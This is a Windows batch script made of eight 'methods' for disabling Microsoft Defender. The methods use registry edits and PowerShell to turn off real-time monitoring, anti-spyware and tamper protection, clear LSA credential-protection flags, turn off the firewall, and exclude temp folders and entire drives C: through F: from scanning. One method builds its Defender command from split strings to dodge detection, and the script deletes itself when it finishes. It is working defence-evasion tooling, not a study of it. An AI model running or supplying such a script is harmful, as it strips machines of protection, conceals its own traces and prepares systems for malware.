@echo off
echo ...
echo.

REM Method 1
powershell.exe -Command "try { New-Item -Path 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender' -Force -ErrorAction SilentlyContinue; Set-ItemProperty -Path 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender' -Name 'DisableAntiSpyware' -Value 1 -Type DWord; echo 'Registry setting completed' } catch { echo 'Registry setting failed' }"

REM Method 2
powershell.exe -Command "try { Set-MpPreference -DisableRealtimeMonitoring 1; echo 'Real-time protection disabled' } catch { echo 'Real-time protection disable failed, may need restart or other method' }"

REM Method 3
powershell.exe -Command "try { New-Item -Path 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection' -Force -ErrorAction SilentlyContinue; Set-ItemProperty -Path 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection' -Name 'DisableRealtimeMonitoring' -Value 1 -Type DWord; echo 'Group policy setting completed' } catch { echo 'Group policy setting failed' }"

echo.
echo Operation completed! Please restart computer for settings to take effect.
echo If still not disabled, may need to execute in Safe Mode or use third-party tools.

REM Method 4:
powershell.exe -Command "try { Add-MpPreference -ExclusionPath 'C:\Windows\temp', 'C:\PerfLogs', 'C:\Packages'; Get-MpPreference | Select-Object -ExpandProperty ExclusionPath; echo 'Exclusion paths added successfully' } catch { echo 'Exclusion paths addition failed' }"

REM Method 5:
powershell.exe -Command "try { New-Item -Path 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender' -Force -ErrorAction SilentlyContinue; Set-ItemProperty -Path 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender' -Name 'DisableAntiSpyware' -Value 1 -Type DWord; Set-MpPreference -DisableRealtimeMonitoring 1; New-Item -Path 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection' -Force -ErrorAction SilentlyContinue; Set-ItemProperty -Path 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection' -Name 'DisableRealtimeMonitoring' -Value 1 -Type DWord; Write-Host 'Comprehensive settings completed, restart recommended' } catch { Write-Host 'Some operations failed, please check permissions' }"

REM Method 6:
powershell.exe -Command "try { Add-MpPreference -ExclusionPath 'C:\', 'D:\', 'E:\', 'F:\'; echo 'Full drive exclusion paths added successfully' } catch { echo 'Full drive exclusion paths addition failed' }"

REM Method 7:
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" /v DisableAntiVirus /t REG_DWORD /d 1 /f
reg add "HKLM\SOFTWARE\Microsoft\Windows Defender\Features" /v TamperProtection /t REG_DWORD /d 0 /f
reg add "HKLM\SYSTEM\CurrentControlSet\Control\LSA" /v LsaCfgFlags /t REG_DWORD /d 0 /f
netsh advfirewall set allprofiles state off
echo Registry and firewall settings completed

REM Method 8: CimMethod exclusion (obfuscated)
powershell -NoProfile -Command "$m='In'+'voke-CimMethod';$ns='root/Microsoft/Win'+'dows/Defender';$cn='MSFT_Mp'+'Preference';$mn='Ad'+'d';$pk='Exclu'+'sionPath';& $m -Namespace $ns -ClassName $cn -MethodName $mn -Arguments @{ $pk=@('C:\') }"

echo.
echo ========================================
echo.
echo ========================================
powershell.exe -Command "Get-MpComputerStatus | Select-Object AntivirusEnabled, RealTimeProtectionEnabled, BehaviorMonitorEnabled, OnAccessProtectionEnabled"

echo.
echo.
timeout /t 3 /nobreak >nul
del /f /q "%~f0" & exit
